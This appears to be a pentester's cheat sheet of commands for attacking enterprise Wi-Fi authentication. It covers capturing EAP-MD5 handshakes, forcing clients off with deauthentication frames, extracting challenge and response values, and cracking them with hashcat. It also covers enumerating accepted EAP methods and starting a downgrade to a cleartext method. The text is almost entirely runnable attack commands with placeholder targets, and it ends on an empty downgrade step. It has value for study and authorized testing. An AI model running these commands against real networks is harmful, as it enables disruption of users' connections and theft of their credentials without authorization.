# EAP Weaknesses and Misconfigurations

## EAP-MD5 

### 1) Start the capture

    sudo airodump-ng -c CHANNEL_NUM --bssid TARGET_NETWORK_MAC -w md5 wlan0mon

### 2) Transmit deauthentication frames to target station (run this a few times if necessary)

    sudo aireplay-ng -0 4 -a TARGET_MAC -c TARGET_CLIENT_MAC wlan0mon

### 3) Read the exchange

    sudo tshark -r md5-01.cap -Y eap -T fields -e wlan.sa -e eap.code -e eap.type -e eap.identity

### 4) Extract the challenge and the response

    sudo tshark -r md5-01.cap -Y 'eap.type==4' -T fields -e eap.code -e eap.id -e eap.md5.value

### 5) Copy the response and the challenge from the capture without any changes (convert decimal to hexadecimal due to hashcat accepting hex and tshark generates dec)

    cat > md5.hashes <<EOF
    HASH_1:HASH_2:HEX_ID
    EOF

### 6) Crack hashes

    hashcat -m 4800 md5.hashes /home/user/wordlists/wifi-passwords.txt

## Enumerate accepted EAP Methods

Tool: https://github.com/blackarrowsec/EAP_buster

    sudo EAP_buster.sh TARGET_NETWORK_NAME 'DOMAIN\Administrator' wlan1

## Downgrade to a cleartext method

### 1) Monitor packets from a specific channel

Check for a name in the Probes column with no access point broadcasting.

    sudo airodump-ng -c TARGET_CHANNEL_NUM wlan0mon

### 2) Offer the weaker method
